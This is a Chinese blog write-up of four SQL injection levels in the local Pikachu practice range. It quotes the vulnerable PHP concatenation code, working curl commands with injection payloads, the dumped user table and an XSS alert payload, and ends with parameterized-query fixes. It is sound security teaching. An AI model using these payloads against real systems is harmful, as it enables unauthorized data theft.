---
title: 'Pikachu 靶场实战：SQL 注入四关通关报告'
date: 2026-12-06 00:20:00
updated: 2026-12-06 00:20:00
categories:
  - 网络渗透
tags:
  - SQL注入
  - 皮卡丘靶场
  - Web安全
  - PHP
description: 记录 Pikachu 增强版 SQL 注入模块已打通的四关：数字型、字符型、搜索型、xx 型。四关拼出四种 SQL 结构，闭合方式各不相同，最后统一归因到参数化查询。
cover: /img/index-banner.jpg
top_img: /img/index-banner.jpg
---

> Pikachu 的 SQL 注入模块一共 10 关，目前已经打通 4 关。这一篇整理数字型、字符型、搜索型、xx 型四关。
>
> 这四关的 payload 长得都很像，但拼出来的 SQL 结构各不相同——**注入的第一步不是背 payload，而是读拼接语句**。先看清变量被引号怎么包，才知道要不要闭合、闭合什么。

### 目录

- [一、数字型：where id=$id](#一、数字型：where-id-id)
- [二、字符型：变量被单引号夹住](#二、字符型：变量被单引号夹住)
- [三、搜索型：like '%$name%'](#三、搜索型：like-‘-name-’)
- [四、xx 型：括号加单引号](#四、xx-型：括号加单引号)
- [五、四关对照与修复](#五、四关对照与修复)

---

## 一、数字型：where id=$id

### 1.1 源码

`vul/sqli/sqli_id.php`：

```php
$id=$_POST['id'];
$query="select username,email from member where id=$id";
```

`id=$id` **没有引号**，程序认定你只会输数字。

![源码：id=$id，两边没有引号](/img/pikachu-vul-13-sqli-int-source.png)

### 1.2 正常状态

先正常查一次 `id=1`：

```bash
curl -s -d "id=1" -d "submit=1" http://127.0.0.1/pikachu/vul/sqli/sqli_id.php | grep -o "hello,[^<]*"
```

![只有一条：vince](/img/pikachu-vul-14-sqli-int-normal.png)

只有 1 条。这个「1」要记住，一会儿用来对比。

### 1.3 注入

把 `id` 的值换成 `1 or 1=1`：

```bash
curl -s --data-urlencode "id=1 or 1=1" -d "submit=1" \
  http://127.0.0.1/pikachu/vul/sqli/sqli_id.php | grep -o "hello,[^<]*"
```

![一条变七条](/img/pikachu-vul-15-sqli-int-injected.png)

**1 条 → 7 条，全表泄露。** 实际执行的语句是：

```sql
select username,email from member where id=1 or 1=1
```

`1=1` 恒真，`or` 让整个条件恒真，每行都匹配。

### 1.4 两个操作细节

- 前端是 `<select>` 下拉框，只有 1~6 六个选项，输不进 `1 or 1=1`。绕过方式：F12 改 `option` 的 `value`，或者干脆用 curl——**前端限制从来不是防护**。
- `submit` 的值随便填。源码只判断 `isset($_POST['submit'])`，只要字段存在就行，所以 `-d "submit=1"` 足够，不用发中文「查询」省掉编码麻烦。

### 1.5 一个真实的认知错误

中途我直接在终端里敲了这句：

```
select id,email from member where username='kobe'
```

结果 zsh 报 `parse error near 'id,email'`：

![SQL 不是终端命令](/img/pikachu-vul-16-sql-as-command.png)

因为 `select` 恰好是 zsh 的内建命令（做菜单循环的），所以它不是 `command not found`，而是抱怨语法。

| 你输入的 | 谁接收 | 谁执行 |
|---|---|---|
| `curl ...` | 本机 zsh | zsh 调用 curl |
| `id=1 or 1=1` | 网络 → PHP | 数据库（被拼接后） |
| `select ...` | 数据库客户端 | MySQL |

**攻击者永远只输入第二层——参数的值。** SQL 语句是 PHP 自己拼的，这才是注入的本质：**你的输入混进了服务器自己写的 SQL 里。**

---

## 二、字符型：变量被单引号夹住

### 2.1 源码

`vul/sqli/sqli_str.php`：

```php
$name=$_GET['name'];
$query="select id,email from member where username='$name'";
```

| 对比 | 数字型 | 字符型 |
|---|---|---|
| 拼接 | `where id=$id` | `where username='$name'` |
| 引号 | 无 | **有，单引号** |
| 传参 | POST（`-d`） | **GET（`-G`）** |

### 2.2 先故意写错，看报错

输入 `kobe' or 1=1`：

```bash
curl -s -G --data-urlencode "name=kobe' or 1=1" -d "submit=1" \
  http://127.0.0.1/pikachu/vul/sqli/sqli_str.php | grep -i error
```

![Fatal error，三重信息泄露](/img/pikachu-vul-17-sqli-str-error.png)

```
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax;
... for the right syntax to use near ''' at line 1
in /var/www/html/pikachu/inc/mysql.inc.php:19
```

拼接后是 `where username='kobe' or 1=1'`——**末尾那个 `'` 落单了**。

这一行报错泄露三样东西：数据库回显的 **SQL 片段**、服务器**绝对路径** `/var/www/html/pikachu/inc/mysql.inc.php`、PHP 版本与错误处理方式。

> 关掉 `display_errors` 是运维底线，但它不修漏洞，只是不给攻击者递刀子。

### 2.3 注入成功

加注释把多余的引号「吃掉」：

```bash
curl -s -G --data-urlencode "name=kobe' or 1=1 #" -d "submit=1" \
  http://127.0.0.1/pikachu/vul/sqli/sqli_str.php | grep -o "your uid:[0-9]*"
```

![7 条](/img/pikachu-vul-18-sqli-str-7rows.png)

| 注释符 | 写法 | 注意 |
|---|---|---|
| `#` | `... #` | MySQL 特有 |
| `-- ` | `... -- 注释` | **横杠后必须有空格**，否则无效 |
| `/* */` | `/* ... */` | 块注释 |

`#` 必须交给 `--data-urlencode`（会编成 `%23`）。如果在浏览器地址栏直接输，**`#` 会被当成锚点，根本不会发给服务器**。

---

## 三、搜索型：like '%$name%'

### 3.1 源码

`vul/sqli/sqli_search.php`：

```php
$query="select username,id,email from member where username like '%$name%'";
```

比字符型多一个 `%`——`like` 的通配符，而且它**紧贴在引号内侧**。

### 3.2 正常状态

正常搜 `k`，拼出 `like '%k%'`，命中「包含 k」的用户：

```bash
curl -s -G --data-urlencode "name=k" -d "submit=1" \
  http://127.0.0.1/pikachu/vul/sqli/sqli_search.php | grep -o "email is: [^<]*"
```

![2 条：kobe、kevin](/img/pikachu-vul-19-sqli-like-normal.png)

### 3.3 注入

规范写法 `k%' or 1=1 #`：

```bash
curl -s -G --data-urlencode "name=k%' or 1=1 #" -d "submit=1" \
  http://127.0.0.1/pikachu/vul/sqli/sqli_search.php | grep -o "email is: [^<]*"
```

![也是 7 条](/img/pikachu-vul-20-sqli-like-7rows.png)

```sql
where username like '%k%' or 1=1 #%'
```

### 3.4 一个容易骗人的地方

先故意**不闭合 `%`**，输 `k' or 1=1 #`，结果**也是 7 条**。拼出来是：

```sql
where username like '%k' or 1=1 #%'
```

`like '%k'` 是错的（匹配「以 k 结尾」，一个都不命中），但 `or 1=1` 恒真，照样全表。

| 利用方式 | 不闭合 `%`（`k'`） | 闭合 `%`（`k%'`） |
|---|---|---|
| `or 1=1` 拿全表 | ✅ 成功（被兜底了） | ✅ 成功 |
| `union select` | ❌ 列位置对不齐，报错 | ✅ 成功 |
| 布尔盲注（`and 1=1`/`and 1=2`） | ❌ 两次结果一样 | ✅ 成功 |

> **判断 payload 对不对，标准不是「出结果了没有」，而是「拼出来的 SQL 结构是否合法」。** `or 1=1` 这种暴力 payload 经常掩盖结构错误，让人误以为自己理解了。

### 3.5 彩蛋：同一个参数，两个洞

回到 `sqli_search.php` 第 34 行：

```php
$html2.="<p class='notice'>用户名中含有{$_GET['name']}的结果如下：<br />";
```

`$_GET['name']` **没做任何转义就输出到 HTML**。同一个参数上同时挂着 SQL 注入和 XSS。

在搜索框里输入：

```
k' or 1=1 #<script>alert(1)</script>
```

![同一个参数同时打穿 SQL 和 XSS](/img/pikachu-vul-21-bonus-alert.png)

7 个用户全部列出：

![注入结果 7 条](/img/pikachu-vul-22-bonus-result.png)

**这一张图说明的事**：一份输入进来，PHP 拿它干了两件不同的事——拼进 SQL、输出到 HTML。两个出口各自需要各自的防护，少一个就漏一个。这就是「纵深防御」要按上下文分别处理，而不是「在入口过滤一下」。

---

## 四、xx 型：括号加单引号

### 4.1 源码

xx 型的拼接比字符型多一层括号：

```php
$name=$_GET['name'];
$query="select id,email from member where username=('$name')";
```

变量被 **单引号 + 圆括号** 包着，形如 `username=('xx')`，所以叫「xx 型」。

### 4.2 payload

打开 xx 型注入页面，输入：

```
') or 1=1 #
```

第一个 `'` 闭合字符串，`)` 闭合括号，`or 1=1` 让条件恒真，`#` 把后面残留的 `')` 注释掉。

![xx 型注入，一次爆出全部用户](/img/sqli-xx-type.png)

### 4.3 成功判据

一次列出全部 7 个用户的 uid 和邮箱：

```text
your uid:1  vince@pikachu.com
your uid:2  allen@pikachu.com
your uid:3  kobe@pikachu.com
your uid:4  grady@pikachu.com
your uid:5  kevin@pikachu.com
your uid:6  test@qq.com
your uid:7  lili@pikachu.com
```

实际执行的语句：

```sql
select id,email from member where username=('') or 1=1 #')
```

### 4.4 成因

和字符型本质相同——用户输入被拼进 SQL 字符串。区别只在闭合方式：字符型只需闭合一个 `'`，xx 型要先闭合 `'`、再闭合 `)`。**看清拼接结构，闭合方式自然就出来了。**

---

## 五、四关对照与修复

### 5.1 四关对照

| 关卡 | 拼接形式 | 闭合方式 | payload |
|---|---|---|---|
| 数字型 | `where id=$id` | 无需闭合 | `1 or 1=1` |
| 字符型 | `where username='$name'` | `'` | `kobe' or 1=1 #` |
| 搜索型 | `where username like '%$name%'` | `%'` | `k%' or 1=1 #` |
| xx 型 | `where username=('$name')` | `')` | `') or 1=1 #` |

四关的共同点：**变量直接拼进 SQL 语句，数据和代码混在同一个字符串里。**

### 5.2 修复：参数化查询

根本解法是预编译 + 参数绑定，让用户输入**永远只是值**，不可能是语法：

```php
$stmt = $link->prepare("select id,email from member where username = ?");
$stmt->bind_param("s", $name);
$stmt->execute();
```

`?` 占位符在 SQL 编译时就确定了结构，传进来的值无论写什么（`'` `or` `#`）都只当作字符串处理。

### 5.3 纵深防御

| 层 | 做什么 |
|---|---|
| **① 根本** | 全部改用参数化查询，禁止字符串拼接 SQL |
| **② 最小权限** | 数据库账号只给必要权限，别用 root |
| **③ 关错误回显** | `display_errors=Off`，错误写日志不回页面 |
| **④ 输入校验** | 类型、长度、白名单，作为辅助而非主力 |

> **注入不是因为用户输了奇怪的字符，而是因为服务器把用户的字符当成了自己的代码。** 参数化查询就是把这两样东西彻底分开。

---

*全部实验在本机隔离靶场完成。对非授权目标使用上述技术属违法行为。*
